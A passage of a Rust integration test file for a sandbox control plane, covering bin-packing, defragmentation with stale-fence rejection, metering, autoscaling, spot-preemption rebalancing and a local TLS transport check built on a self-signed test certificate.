            key: SandboxKey::new(tenant, SandboxId::new(sb).expect("sb")).expect("key"),
            spec: SandboxSpec {
                image_ref: "/rootfs.ext4".to_owned(),
                vcpu_count: vcpu,
                memory_mib: mem,
                hard_ttl: Some(Duration::from_secs(3600)),
                lease_ttl: Some(Duration::from_secs(600)),
                renewal_window: Duration::from_secs(30),
            },
            idempotency_key: IdempotencyKey::new(key).expect("idem"),
            now_unix_ms: now,
        };

    // 1) Bin-Packing (MostLoaded): pack 4 x (1 vCPU, 1024 MiB) onto node-a, leaving node-b & node-c empty!
    for i in 1..=4 {
        let sb = format!("pack-{i}");
        let created = plane
            .create(make_create(
                "t-pack",
                &sb,
                1,
                1024,
                &format!("c-{sb}"),
                10_000,
            ))
            .expect("create");
        let chosen = plane
            .state()
            .expect("state")
            .select_node_for_spec_with_strategy(
                1,
                1024,
                10_000,
                60_000,
                SchedulerStrategy::MostLoaded,
            )
            .expect("select node");
        assert_eq!(
            chosen.id, "node-a",
            "MostLoaded bin-packing must fill node-a before waking empty nodes (iteration {i})"
        );
        let assigned = plane
            .assign_node(
                &created.sandbox.key,
                &NodeId::new(chosen.id).expect("node"),
                created.sandbox.revision,
                IdempotencyKey::new(format!("a-{sb}")).expect("idem"),
            )
            .expect("assign");
        plane
            .apply_node_event_at(
                &created.sandbox.key,
                NodeEvent {
                    operation_id: assigned.operation_id,
                    sandbox: sb,
                    generation: assigned.generation,
                    fence_token: assigned.fence_token,
                    observed: SandboxStateWire::Running,
                    checkpoint: None,
                    error: None,
                    attestation: None,
                },
                10_000,
            )
            .expect("running");
    }
    let caps = plane.state().expect("state").node_capacities();
    assert_eq!(
        caps.iter()
            .find(|n| n.id == "node-a")
            .unwrap()
            .active_sandboxes,
        4
    );
    assert_eq!(
        caps.iter()
            .find(|n| n.id == "node-b")
            .unwrap()
            .active_sandboxes,
        0
    );
    assert_eq!(
        caps.iter()
            .find(|n| n.id == "node-c")
            .unwrap()
            .active_sandboxes,
        0
    );

    // 2) Defragmentation + Anti-Split-Brain Fencing on fresh ControlPlane.
    let mut defrag_plane = ControlPlane::new(MemoryStore::default());
    defrag_plane
        .heartbeat(NodeId::new("node-busy").expect("node"), 4, 8192, 10_000)
        .expect("hb");
    defrag_plane
        .heartbeat(NodeId::new("node-sparse").expect("node"), 4, 8192, 10_000)
        .expect("hb");

    // Place 2 sandboxes on node-busy (50%) and 1 on node-sparse (25%).
    for (sb, node_name) in [
        ("busy-1", "node-busy"),
        ("busy-2", "node-busy"),
        ("mig-1", "node-sparse"),
    ] {
        let cr = defrag_plane
            .create(make_create(
                "t-defrag",
                sb,
                1,
                1024,
                &format!("cr-{sb}"),
                10_000,
            ))
            .expect("create");
        let asgn = defrag_plane
            .assign_node(
                &cr.sandbox.key,
                &NodeId::new(node_name).expect("node"),
                cr.sandbox.revision,
                IdempotencyKey::new(format!("as-{sb}")).expect("idem"),
            )
            .expect("assign");
        defrag_plane
            .apply_node_event_at(
                &cr.sandbox.key,
                NodeEvent {
                    operation_id: asgn.operation_id,
                    sandbox: sb.to_owned(),
                    generation: asgn.generation,
                    fence_token: asgn.fence_token,
                    observed: SandboxStateWire::Running,
                    checkpoint: None,
                    error: None,
                    attestation: None,
                },
                10_000,
            )
            .expect("running");
    }

    let defrag_cfg = DefragConfig {
        max_source_utilization_pct: 35,
        max_migrations: 4,
        max_heartbeat_age_ms: 60_000,
        now_unix_ms: 20_000,
        ..DefragConfig::default()
    };
    // Step 1: initiates Pause on mig-1.
    let step1 = defrag_plane
        .execute_defrag_step(&defrag_cfg, false)
        .expect("defrag step 1");
    assert_eq!(step1.planned.len(), 1);
    assert_eq!(step1.planned[0].sandbox, "mig-1");
    assert_eq!(step1.planned[0].source_node, "node-sparse");
    assert_eq!(step1.planned[0].target_node, "node-busy");
    assert_eq!(step1.paused_operations.len(), 1);

    let mig_key = SandboxKey::new("t-defrag", SandboxId::new("mig-1").expect("sb")).expect("key");
    let before_pause = defrag_plane
        .state()
        .expect("state")
        .sandboxes
        .into_iter()
        .find(|s| s.sandbox == "mig-1")
        .expect("mig-1");
    let old_gen = before_pause.runtime_generation;
    let old_fence = before_pause.fence_token;

    // Source node completes Pause & commits checkpoint.
    defrag_plane
        .apply_node_event_at(
            &mig_key,
            NodeEvent {
                operation_id: step1.paused_operations[0].clone(),
                sandbox: "mig-1".to_owned(),
                generation: old_gen,
                fence_token: old_fence,
                observed: SandboxStateWire::Paused,
                checkpoint: Some(mabox_control::CheckpointRef {
                    checkpoint_id: format!("defrag-g{old_gen}-node-busy"),
                    source_sandbox: "mig-1".to_owned(),
                }),
                error: None,
                attestation: None,
            },
            25_000,
        )
        .expect("paused");

    // Step 2: restores mig-1 onto node-busy with strictly higher generation & fence_token!
    let step2 = defrag_plane
        .execute_defrag_step(&defrag_cfg, false)
        .expect("defrag step 2");
    assert_eq!(step2.restored_operations.len(), 1);
    let migrated = defrag_plane
        .state()
        .expect("state")
        .sandboxes
        .into_iter()
        .find(|s| s.sandbox == "mig-1")
        .expect("mig-1");
    assert_eq!(migrated.assigned_node.as_deref(), Some("node-busy"));
    assert!(
        migrated.runtime_generation > old_gen && migrated.fence_token > old_fence,
        "migrated sandbox must strictly increment generation & fence_token"
    );

    // Anti-Split-Brain Fence Oracle: stale Running event from old source node MUST be rejected!
    let stale_err = defrag_plane
        .apply_node_event_at(
            &mig_key,
            NodeEvent {
                operation_id: step2.restored_operations[0].clone(),
                sandbox: "mig-1".to_owned(),
                generation: old_gen,
                fence_token: old_fence,
                observed: SandboxStateWire::Running,
                checkpoint: None,
                error: None,
                attestation: None,
            },
            26_000,
        )
        .expect_err("stale source-node fence token MUST be rejected");
    assert!(matches!(stale_err, ControlError::StaleFence { .. }));

    // Target node completes restore with new fence token.
    defrag_plane
        .apply_node_event_at(
            &mig_key,
            NodeEvent {
                operation_id: step2.restored_operations[0].clone(),
                sandbox: "mig-1".to_owned(),
                generation: migrated.runtime_generation,
                fence_token: migrated.fence_token,
                observed: SandboxStateWire::Running,
                checkpoint: None,
                error: None,
                attestation: None,
            },
            30_000,
        )
        .expect("target restore running");
    let final_caps = defrag_plane.state().expect("state").node_capacities();
    assert_eq!(
        final_caps
            .iter()
            .find(|n| n.id == "node-sparse")
            .unwrap()
            .active_sandboxes,
        0,
        "sparse source node must be completely drained (0 active sandboxes)"
    );
    assert_eq!(
        final_caps
            .iter()
            .find(|n| n.id == "node-busy")
            .unwrap()
            .active_sandboxes,
        3
    );

    // 3) Per-Second Tenant Metering Exactness across Running -> Pause -> Resume -> Crash -> Restore -> Stop.
    let mut meter_plane = ControlPlane::new(MemoryStore::default());
    meter_plane
        .heartbeat(NodeId::new("n1").expect("node"), 8, 16_384, 1_000)
        .expect("hb");
    let m_cr = meter_plane
        .create(make_create("acme", "meter-sb", 2, 512, "m-cr", 1_000))
        .expect("create");
    let m_key = m_cr.sandbox.key.clone();
    let m_asgn = meter_plane
        .assign_node(
            &m_key,
            &NodeId::new("n1").expect("node"),
            m_cr.sandbox.revision,
            IdempotencyKey::new("m-asgn").expect("idem"),
        )
        .expect("assign");
    // [10s .. 25s] = 15.0s Running
    let run1 = NodeEvent {
        operation_id: m_asgn.operation_id,
        sandbox: "meter-sb".to_owned(),
        generation: m_asgn.generation,
        fence_token: m_asgn.fence_token,
        observed: SandboxStateWire::Running,
        checkpoint: None,
        error: None,
        attestation: None,
    };
    meter_plane
        .apply_node_event_at(&m_key, run1.clone(), 10_000)
        .expect("run1");
    // Idempotent replay of run1 must NOT double-count!
    meter_plane
        .apply_node_event_at(&m_key, run1, 12_000)
        .expect("run1 replay");

    let rev = meter_plane.state().unwrap().sandboxes[0].revision;
    let m_pause = meter_plane
        .pause(
            &m_key,
            rev,
            IdempotencyKey::new("m-pause").expect("idem"),
            "cp-m1",
        )
        .expect("pause");
    meter_plane
        .apply_node_event_at(
            &m_key,
            NodeEvent {
                operation_id: m_pause.operation_id.clone(),
                sandbox: "meter-sb".to_owned(),
                generation: m_pause.sandbox.runtime_generation,
                fence_token: m_pause.sandbox.fence_token,
                observed: SandboxStateWire::Paused,
                checkpoint: Some(mabox_control::CheckpointRef {
                    checkpoint_id: "cp-m1".to_owned(),
                    source_sandbox: "meter-sb".to_owned(),
                }),
                error: None,
                attestation: None,
            },
            25_000,
        )
        .expect("paused");
    meter_plane
        .record_audit(
            "acme",
            "meter-sb",
            "metering.telemetry",
            "node-agent",
            25_000,
            Some(m_pause.operation_id),
            serde_json::json!({
                "proxy_egress_bytes": 123_456_u64,
                "paused_storage_bytes": 67_108_864_u64,
                "generation": m_pause.sandbox.runtime_generation,
                "fence_token": m_pause.sandbox.fence_token,
            }),
        )
        .expect("telemetry 1");

    // [40s .. 50s] = 10.0s Running, then Node Restart Crash at 50s!
    let rev = meter_plane.state().unwrap().sandboxes[0].revision;
    let m_res = meter_plane
        .resume(&m_key, rev, IdempotencyKey::new("m-res").expect("idem"))
        .expect("resume");
    meter_plane
        .apply_node_event_at(
            &m_key,
            NodeEvent {
                operation_id: m_res.operation_id,
                sandbox: "meter-sb".to_owned(),
                generation: m_res.sandbox.runtime_generation,
                fence_token: m_res.sandbox.fence_token,
                observed: SandboxStateWire::Running,
                checkpoint: None,
                error: None,
                attestation: None,
            },
            40_000,
        )
        .expect("resumed");
    meter_plane
        .mark_node_restarted_at(&NodeId::new("n1").expect("node"), 50_000)
        .expect("node crash/restart at 50s");

    // [55s .. 65s] = 10.0s Running after crash recovery, then Destroyed at 65s!
    let rev = meter_plane.state().unwrap().sandboxes[0].revision;
    let recover_cmd = meter_plane
        .assign_node(
            &m_key,
            &NodeId::new("n1").expect("node"),
            rev,
            IdempotencyKey::new("m-rec").expect("idem"),
        )
        .expect("recover assign");
    meter_plane
        .apply_node_event_at(
            &m_key,
            NodeEvent {
                operation_id: recover_cmd.operation_id,
                sandbox: "meter-sb".to_owned(),
                generation: recover_cmd.generation,
                fence_token: recover_cmd.fence_token,
                observed: SandboxStateWire::Running,
                checkpoint: None,
                error: None,
                attestation: None,
            },
            55_000,
        )
        .expect("recovered running");
    let rev = meter_plane.state().unwrap().sandboxes[0].revision;
    let m_dest = meter_plane
        .destroy(&m_key, rev, IdempotencyKey::new("m-dest").expect("idem"))
        .expect("destroy");
    meter_plane
        .apply_node_event_at(
            &m_key,
            NodeEvent {
                operation_id: m_dest.operation_id.clone(),
                sandbox: "meter-sb".to_owned(),
                generation: m_dest.sandbox.runtime_generation,
                fence_token: m_dest.sandbox.fence_token,
                observed: SandboxStateWire::Stopped,
                checkpoint: None,
                error: None,
                attestation: None,
            },
            65_000,
        )
        .expect("stopped");
    meter_plane
        .record_audit(
            "acme",
            "meter-sb",
            "metering.telemetry",
            "node-agent",
            65_000,
            Some(m_dest.operation_id),
            serde_json::json!({
                "proxy_egress_bytes": 654_321_u64,
                "paused_storage_bytes": 0_u64,
                "generation": m_dest.sandbox.runtime_generation,
                "fence_token": m_dest.sandbox.fence_token,
            }),
        )
        .expect("telemetry 2");

    let full_report = meter_plane
        .state()
        .expect("state")
        .compute_metering(Some("acme"), 0, 70_000);
    assert!((full_report.total_active_vcpu_seconds - 70.0).abs() < 1e-6); // 35s * 2 vCPU = 70.0
    assert!((full_report.total_active_memory_gib_seconds - 17.5).abs() < 1e-6); // 35s * 0.5 GiB = 17.5
    assert_eq!(full_report.total_proxy_egress_bytes, 777_777);
    assert_eq!(
        full_report.total_paused_storage_bytes, 0,
        "stopped sandbox must report 0 paused storage bytes"
    );

    // Sub-window while paused [20s .. 45s]: [20..25] (5s) + [40..45] (5s) = 10s, and paused_storage_bytes = 64 MiB at t=30s!
    let mid_paused =
        meter_plane
            .state()
            .expect("state")
            .compute_metering(Some("acme"), 20_000, 30_000);
    assert!((mid_paused.total_active_vcpu_seconds - 10.0).abs() < 1e-6); // 5s * 2 vCPU
    assert_eq!(mid_paused.total_paused_storage_bytes, 67_108_864);
    let partial =
        meter_plane
            .state()
            .expect("state")
            .compute_metering(Some("acme"), 20_000, 45_000);
    assert!((partial.total_active_vcpu_seconds - 20.0).abs() < 1e-6); // 10s * 2 vCPU

    // 4) Serverless 0->N Autoscaler (Scale-to-Zero vs Warm Seed + Intel-only GCE guardrail).
    let mut scale_plane = ControlPlane::new(MemoryStore::default());
    scale_plane
        .create(make_create("t-auto", "pending-1", 1, 256, "auto-c1", 1_000))
        .expect("pending sandbox");
    let mut auto_state = AutoscalerState::default();
    let policy_zero = AutoscalerPolicy {
        min_nodes: 0,
        max_nodes: 4,
        node_vcpu: 8,
        node_memory_mib: 16_384,
        idle_cooldown_ms: 300_000,
        headroom_vcpu: 0,
        headroom_memory_mib: 0,
        enable_defrag: true,
        ..AutoscalerPolicy::default()
    };
    let d_up = auto_state.reconcile(&policy_zero, &scale_plane.state().unwrap(), &[], 1_000);
    assert_eq!(
        d_up.scale_up_count, 1,
        "pending sandbox at 0 nodes must scale up 0 -> 1"
    );

    // Idle node scales back to 0 after cooldown when min_nodes == 0, but stays at 1 when min_nodes == 1.
    let empty_plane = ControlPlane::new(MemoryStore::default());
    let inst = vec![CloudWorkerInstance {
        name: "mabox-worker-1".to_owned(),
        zone: "us-central1-a".to_owned(),
        machine_type: "n4-highcpu-8".to_owned(),
        spot: true,
        created_unix_ms: 1_000,
        trusted_tenant_scope: None,
    }];
    let d_before_cd =
        auto_state.reconcile(&policy_zero, &empty_plane.state().unwrap(), &inst, 10_000);
    assert_eq!(d_before_cd.scale_down_nodes, Vec::<String>::new());
    let d_after_cd =
        auto_state.reconcile(&policy_zero, &empty_plane.state().unwrap(), &inst, 320_000);
    assert_eq!(
        d_after_cd.scale_down_nodes,
        vec!["mabox-worker-1".to_owned()]
    );

    let policy_warm = AutoscalerPolicy {
        min_nodes: 1,
        ..policy_zero
    };
    let d_warm = auto_state.reconcile(&policy_warm, &empty_plane.state().unwrap(), &inst, 600_000);
    assert_eq!(
        d_warm.scale_down_nodes,
        Vec::<String>::new(),
        "warm seed mode (min_nodes=1) must retain the 1 seed node"
    );

    // Intel KVM nested-virt guardrail rejects AMD c3d / n2d and accepts n4-highcpu / c3-highcpu / c3-standard-192-metal.
    let make_gce = |machine_type: &str| {
        GceWorkerDriver::new(GceWorkerConfig {
            project: "proj".to_owned(),
            zone: "us-central1-a".to_owned(),
            machine_type: machine_type.to_owned(),
            spot: true,
            startup_script_path: None,
            instance_prefix: "mabox-w".to_owned(),
            labels: BTreeMap::new(),
            local_ssd_count: 1,
            ..GceWorkerConfig::default()
        })
    };
    assert!(make_gce("n4-highcpu-8").is_ok());
    assert!(make_gce("c3-highcpu-8").is_ok());
    assert!(make_gce("c3-standard-192-metal").is_ok());
    assert!(
        make_gce("c3d-highcpu-8").is_err(),
        "AMD c3d lacks nested KVM on GCP"
    );
    assert!(
        make_gce("n2d-standard-8").is_err(),
        "AMD n2d lacks nested KVM on GCP"
    );
}

/// Oracle 12 (Wave 7): Controlled Mild Overcommit Sponge, Smooth Idle-First Rebalance
/// Evacuation, Busy-Exec Protection, Spot Preemption Replacement, 0-Node Auto-Claim,
/// Lock-Free HA Embedded Autoscaler CAS Lease, Mixed Seed/Burst Tiers + Spot Fallback,
/// and Verified Native HTTPS/TLS Control Transport.
#[test]
#[allow(clippy::too_many_lines)]
fn wave7_mild_overcommit_sponge_rebalance_ha_autoscaler_and_https_oracle() {
    use mabox_control::autoscaler::{
        AutoscalerPolicy, AutoscalerState, CloudWorkerInstance, GceWorkerConfig, GceWorkerDriver,
        ScaleUpRole,
    };
    use mabox_control::{
        ControlError, ControlPlane, CreateRequest, ExecRequest, IdempotencyKey, MemoryStore,
        NodeEvent, NodeHeartbeatMetrics, NodeId, RebalanceConfig, RebalanceReason, SandboxKey,
        SandboxStateWire, SchedulerStrategy,
    };
    use mabox_core::{SandboxId, SandboxSpec};
    use openssl::asn1::Asn1Time;
    use openssl::hash::MessageDigest;
    use openssl::pkey::PKey;
    use openssl::rsa::Rsa;
    use openssl::ssl::{SslAcceptor, SslMethod};
    use openssl::x509::extension::SubjectAlternativeName;
    use openssl::x509::{X509, X509NameBuilder};
    use std::collections::BTreeMap;
    use std::io::{Read, Write};
    use std::net::TcpListener;
    use std::thread;
    use std::time::Duration;

    let make_create =
        |tenant: &str, sb: &str, vcpu: u8, mem: u32, idem: &str, now: u64| CreateRequest {
            key: SandboxKey::new(tenant, SandboxId::new(sb).expect("sb")).expect("key"),
            spec: SandboxSpec {
                image_ref: "/rootfs.ext4".to_owned(),
                vcpu_count: vcpu,
                memory_mib: mem,
                hard_ttl: Some(Duration::from_secs(3600)),
                lease_ttl: Some(Duration::from_secs(600)),
                renewal_window: Duration::from_secs(60),
            },
            idempotency_key: IdempotencyKey::new(idem).expect("idem"),
            now_unix_ms: now,
        };

    // 1) 0-Node pending queue -> Autoscaler 0->1 -> Auto-claim on first worker heartbeat!
    let mut plane = ControlPlane::new(MemoryStore::default());
    let queued_key = SandboxKey::new("t-w7", SandboxId::new("queued-sb").unwrap()).unwrap();
    plane
        .create(make_create("t-w7", "queued-sb", 1, 1024, "cr-q1", 1_000))
        .expect("create queued");
    assert_eq!(
        plane
            .queue_pending_assignment(&queued_key, 1)
            .expect("queue"),
        1
    );
    let mut auto = AutoscalerState::new();
    let policy_zero = AutoscalerPolicy {
        min_nodes: 0,
        max_nodes: 4,
        node_vcpu: 4,
        node_memory_mib: 8_192,
        idle_cooldown_ms: 300_000,
        ..AutoscalerPolicy::default()
    };
    let d_wake = auto.reconcile(&policy_zero, &plane.state().unwrap(), &[], 1_000);
    assert_eq!(d_wake.scale_up_count, 1);

    // Seed worker registers with 4C/8G physical baseline and 1.5x/1.35x mild overcommit sponge (6C / 11059 MiB).
    let seed = NodeId::new("mabox-worker-seed-1").expect("seed");
    plane
        .heartbeat_with_metrics(
            seed.clone(),
            NodeHeartbeatMetrics {
                capacity_cpu: 6,
                capacity_memory_mib: 11_059,
                physical_cpu: 4,
                physical_memory_mib: 8_192,
                host_memory_used_pct: 25,
                preempting: false,
                ..NodeHeartbeatMetrics::default()
            },
            2_000,
        )
        .expect("hb seed");
    let claimed = plane
        .claim_pending_assignments(SchedulerStrategy::MostLoaded, 2_000, 60_000)
        .expect("auto-claim");
    assert_eq!(claimed.len(), 1);
    assert_eq!(claimed[0].0, seed);
    assert_eq!(claimed[0].1.sandbox, "queued-sb");
    plane
        .apply_node_event_at(
            &SandboxKey::new("t-w7", SandboxId::new("queued-sb").unwrap()).unwrap(),
            NodeEvent {
                operation_id: claimed[0].1.operation_id.clone(),
                sandbox: "queued-sb".to_owned(),
                generation: claimed[0].1.generation,
                fence_token: claimed[0].1.fence_token,
                observed: SandboxStateWire::Running,
                checkpoint: None,
                error: None,
                attestation: None,
            },
            2_500,
        )
        .expect("queued-sb running");

    // 2) Burst 4 more 1vCPU/1536MiB sandboxes onto the 4C physical seed -> spills into 1.5x sponge (5/4 vCPU)
    //    with ZERO queuing! Mark sb-busy with an active in-flight Exec so rebalance MUST skip it!
    for (idx, (sb_name, ts)) in [
        ("sb-busy", 3_000_u64),
        ("sb-idle-oldest", 3_100),
        ("sb-idle-mid", 3_200),
        ("sb-idle-newest", 3_300),
    ]
    .into_iter()
    .enumerate()
    {
        let cr = plane
            .create(make_create(
                "t-w7",
                sb_name,
                1,
                1536,
                &format!("cr-{idx}"),
                ts,
            ))
            .expect("create burst");
        let chosen = plane
            .state()
            .unwrap()
            .select_node_for_spec_with_strategy(1, 1536, ts, 60_000, SchedulerStrategy::MostLoaded)
            .expect("sponge absorbs burst immediately without queuing");
        assert_eq!(chosen.id, seed.as_str());
        let cmd = plane
            .assign_node(
                &cr.sandbox.key,
                &seed,
                cr.sandbox.revision,
                IdempotencyKey::new(format!("asgn-{idx}")).unwrap(),
            )
            .expect("assign");
        plane
            .apply_node_event_at(
                &cr.sandbox.key,
                NodeEvent {
                    operation_id: cmd.operation_id,
                    sandbox: sb_name.to_owned(),
                    generation: cmd.generation,
                    fence_token: cmd.fence_token,
                    observed: SandboxStateWire::Running,
                    checkpoint: None,
                    error: None,
                    attestation: None,
                },
                ts + 50,
            )
            .expect("running");
    }

    // Queue an active in-flight Exec on `queued-sb` and `sb-busy` so oldest truly idle is `sb-idle-oldest`.
    for (sb_name, req_id) in [("queued-sb", 1_u64), ("sb-busy", 2_u64)] {
        let key = SandboxKey::new("t-w7", SandboxId::new(sb_name).unwrap()).unwrap();
        let rev = plane
            .state()
            .unwrap()
            .sandboxes
            .into_iter()
            .find(|s| s.sandbox == sb_name)
            .unwrap()
            .revision;
        plane
            .exec(
                &key,
                rev,
                IdempotencyKey::new(format!("exec-busy-{sb_name}")).unwrap(),
                ExecRequest {
                    request_id: req_id,
                    program: "/bin/sleep".to_owned(),
                    args: vec!["10".to_owned()],
                    cwd: None,
                    env: BTreeMap::new(),
                    timeout_ms: Some(15_000),
                },
            )
            .expect("start busy exec");
    }

    // Seed node is now overcommitted (5/4 physical vCPU) -> Autoscaler immediately requests 1 Burst worker!
    let seed_inst = CloudWorkerInstance {
        name: seed.as_str().to_owned(),
        zone: "us-central1-a".to_owned(),
        machine_type: "c3-highcpu-4".to_owned(),
        spot: true,
        created_unix_ms: 1_000,
        trusted_tenant_scope: None,
    };
    let policy_warm = AutoscalerPolicy {
        min_nodes: 1,
        max_nodes: 4,
        node_vcpu: 8,
        node_memory_mib: 16_384,
        ..AutoscalerPolicy::default()
    };
    let d_sponge = auto.reconcile(
        &policy_warm,
        &plane.state().unwrap(),
        std::slice::from_ref(&seed_inst),
        4_000,
    );
    assert_eq!(d_sponge.scale_up_count, 1);
    assert_eq!(d_sponge.scale_up_roles, vec![ScaleUpRole::Burst]);

    // 3) Burst node arrives: comfort-zone-first scheduling prefers burst over overcommitted seed,
    //    AND smooth rebalance evacuates ONLY `sb-idle-oldest` (strictly skipping busy exec sandboxes
    //    and stopping as soon as seed returns to 4/4 physical 1:1 comfort!).
    let burst = NodeId::new("mabox-worker-burst-2").expect("burst");
    plane
        .heartbeat_with_metrics(
            burst.clone(),
            NodeHeartbeatMetrics {
                capacity_cpu: 12,
                capacity_memory_mib: 22_000,
                physical_cpu: 8,
                physical_memory_mib: 16_384,
                host_memory_used_pct: 15,
                preempting: false,
                ..NodeHeartbeatMetrics::default()
            },
            5_000,
        )
        .expect("hb burst");
    let next_place = plane
        .state()
        .unwrap()
        .select_node_for_spec_with_strategy(1, 512, 5_000, 60_000, SchedulerStrategy::MostLoaded)
        .expect("comfort zone beats sponge");
    assert_eq!(
        next_place.id,
        burst.as_str(),
        "1:1 comfort-zone node must strictly beat overcommitted sponge node"
    );

    let rebal_cfg = RebalanceConfig {
        now_unix_ms: 5_100,
        ..RebalanceConfig::default()
    };
    let rebal_step1 = plane
        .execute_rebalance_step(&rebal_cfg, false)
        .expect("rebalance step 1");
    assert_eq!(
        rebal_step1.planned.len(),
        1,
        "must shed exactly 1 excess sandbox to return seed from 5/4 back to 4/4 physical"
    );
    assert_eq!(
        rebal_step1.planned[0].reason,
        RebalanceReason::Overcommitted
    );
    assert_eq!(
        rebal_step1.planned[0].migration.sandbox, "sb-idle-oldest",
        "must protect busy sandboxes and pick oldest-idle sandbox first"
    );
    assert_eq!(rebal_step1.planned[0].migration.target_node, burst.as_str());

    let mig_key = SandboxKey::new("t-w7", SandboxId::new("sb-idle-oldest").unwrap()).unwrap();
    let old_gen = rebal_step1.planned[0].migration.current_generation;
    let old_fence = rebal_step1.planned[0].migration.current_fence_token;
    plane
        .apply_node_event_at(
            &mig_key,
            NodeEvent {
                operation_id: rebal_step1.paused_operations[0].clone(),
                sandbox: "sb-idle-oldest".to_owned(),
                generation: old_gen,
                fence_token: old_fence,
                observed: SandboxStateWire::Paused,
                checkpoint: Some(mabox_control::CheckpointRef {
                    checkpoint_id: format!("rebalance-overcommitted-g{old_gen}-{}", burst.as_str()),
                    source_sandbox: "sb-idle-oldest".to_owned(),
                }),
                error: None,
                attestation: None,
            },
            5_200,
        )
        .expect("paused");
    let rebal_step2 = plane
        .execute_rebalance_step(&rebal_cfg, false)
        .expect("rebalance step 2");
    assert_eq!(rebal_step2.restored_operations.len(), 1);
    assert_eq!(rebal_step2.overcommitted_nodes, Vec::<String>::new());

    // Anti-split-brain fence check: stale source event MUST fail closed!
    let stale = plane
        .apply_node_event_at(
            &mig_key,
            NodeEvent {
                operation_id: rebal_step2.restored_operations[0].clone(),
                sandbox: "sb-idle-oldest".to_owned(),
                generation: old_gen,
                fence_token: old_fence,
                observed: SandboxStateWire::Running,
                checkpoint: None,
                error: None,
                attestation: None,
            },
            5_300,
        )
        .expect_err("stale source fence must fail closed");
    assert!(matches!(stale, ControlError::StaleFence { .. }));

    // 4) Spot Preemption: marking seed `preempting = true` blocks new placements, triggers
    //    proactive evacuation (idle first, then busy!), and triggers replacement scale-up.
    plane
        .heartbeat_with_metrics(
            seed.clone(),
            NodeHeartbeatMetrics {
                capacity_cpu: 0,
                capacity_memory_mib: 0,
                physical_cpu: 4,
                physical_memory_mib: 8_192,
                host_memory_used_pct: 55,
                preempting: true,
                ..NodeHeartbeatMetrics::default()
            },
            6_000,
        )
        .expect("hb preempting");
    let preempt_plans = plane.state().unwrap().plan_rebalance(&RebalanceConfig {
        now_unix_ms: 6_100,
        ..RebalanceConfig::default()
    });
    assert_eq!(preempt_plans.len(), 4);
    assert!(
        preempt_plans
            .iter()
            .all(|p| p.reason == RebalanceReason::Preempting)
    );
    // Idle sandboxes (`sb-idle-mid`, `sb-idle-newest`) must be ordered strictly before busy ones!
    assert_eq!(preempt_plans[0].migration.sandbox, "sb-idle-mid");
    assert_eq!(preempt_plans[1].migration.sandbox, "sb-idle-newest");

    // 5) Embedded HA Control-Plane Autoscaler lock-free CAS lease prevents split-brain across
    //    concurrent Cloud Run replicas and persists `idle_since_ms` across scale-to-zero restarts!
    let lease_r1 = plane
        .try_acquire_autoscaler_lease("cloudrun-rev1", 10_000, 30_000)
        .expect("acquire r1");
    assert!(lease_r1.is_some());
    let lease_r2 = plane
        .try_acquire_autoscaler_lease("cloudrun-rev2", 15_000, 30_000)
        .expect("contend r2");
    assert!(
        lease_r2.is_none(),
        "concurrent Cloud Run replica must skip while lease is live"
    );
    let mut persisted_idle = BTreeMap::new();
    persisted_idle.insert("mabox-worker-burst-2".to_owned(), 10_000);
    plane
        .commit_autoscaler_state("cloudrun-rev1", &persisted_idle, true)
        .expect("commit r1");
    let lease_r2_after = plane
        .try_acquire_autoscaler_lease("cloudrun-rev2", 16_000, 30_000)
        .expect("acquire r2 after release")
        .expect("r2 acquires released lease");
    assert_eq!(
        lease_r2_after.get("mabox-worker-burst-2"),
        Some(&10_000),
        "idle cooldown timestamp must survive across stateless Cloud Run instances"
    );

    // 6) Mixed Seed/Burst tiers + Spot stockout fallback chain (Spot primary -> Spot fallback -> On-Demand).
    let gce_driver = GceWorkerDriver::new(GceWorkerConfig {
        project: "mabox-prod".to_owned(),
        zone: "us-central1-a".to_owned(),
        machine_type: "n4-highcpu-8".to_owned(),
        seed_machine_type: Some("c3-highcpu-4".to_owned()),
        fallback_machine_types: vec!["c3-highcpu-8".to_owned()],
        fallback_zones: vec!["us-central1-b".to_owned()],
        fallback_to_on_demand: true,
        spot: true,
        ..GceWorkerConfig::default()
    })
    .expect("valid mixed-tier GCE driver");
    let mut attempts = 0_usize;
    let created = gce_driver
        .create_instance_with_runner("mabox-seed-1", ScaleUpRole::Seed, |args| {
            attempts += 1;
            // Fail all 6 Spot attempts (3 shapes x 2 zones) with stockout -> must succeed on 1st On-Demand attempt!
            if args.iter().any(|a| a == "--provisioning-model=SPOT") {
                Err("ZONE_RESOURCE_POOL_EXHAUSTED".to_owned())
            } else {
                Ok(())
            }
        })
        .expect("On-Demand fallback must succeed after Spot exhaustion");
    assert_eq!(attempts, 7);
    assert!(!created.spot);
    assert_eq!(created.machine_type, "c3-highcpu-4");
    assert_eq!(created.zone, "us-central1-a");

    // 7) Verified native HTTPS/TLS transport (shared by mabox-autoscaler & mabox-node-agent).
    let rsa = Rsa::generate(2048).expect("rsa");
    let pkey = PKey::from_rsa(rsa).expect("pkey");
    let mut name = X509NameBuilder::new().expect("name");
    name.append_entry_by_text("CN", "localhost").expect("cn");
    let name = name.build();
    let mut builder = X509::builder().expect("x509");
    builder.set_version(2).expect("v3");
    builder.set_subject_name(&name).expect("subj");
    builder.set_issuer_name(&name).expect("issuer");
    builder.set_pubkey(&pkey).expect("pubkey");
    builder
        .set_not_before(Asn1Time::days_from_now(0).expect("nb").as_ref())
        .expect("nb");
    builder
        .set_not_after(Asn1Time::days_from_now(7).expect("na").as_ref())
        .expect("na");
    let san = SubjectAlternativeName::new()
        .dns("localhost")
        .ip("127.0.0.1")
        .build(&builder.x509v3_context(None, None))
        .expect("san");
    builder.append_extension(san).expect("ext");
    builder.sign(&pkey, MessageDigest::sha256()).expect("sign");
    let cert = builder.build();

    let ca_path =
        std::env::temp_dir().join(format!("mabox-w7-oracle-ca-{}.pem", std::process::id()));
    std::fs::write(&ca_path, cert.to_pem().expect("pem")).expect("write ca");

    let mut acceptor = SslAcceptor::mozilla_intermediate_v5(SslMethod::tls_server()).expect("ssl");
    acceptor.set_private_key(&pkey).expect("key");
    acceptor.set_certificate(&cert).expect("cert");
    let acceptor = acceptor.build();

    let listener = TcpListener::bind("127.0.0.1:0").expect("bind tls");
    let port = listener.local_addr().expect("addr").port();
    let tls_server = thread::spawn(move || {
        let (tcp, _) = listener.accept().expect("accept tls");
        let mut tls = acceptor.accept(tcp).expect("handshake");
        let mut buf = [0_u8; 1024];
        let n = tls.read(&mut buf).expect("read tls");
        let req = String::from_utf8_lossy(&buf[..n]);
        assert!(req.starts_with("GET /v1/state HTTP/1.1"));
        assert!(req.contains("Authorization: Bearer tls-token"));
        let body = br#"{"ok":true}"#;
        let resp = format!(
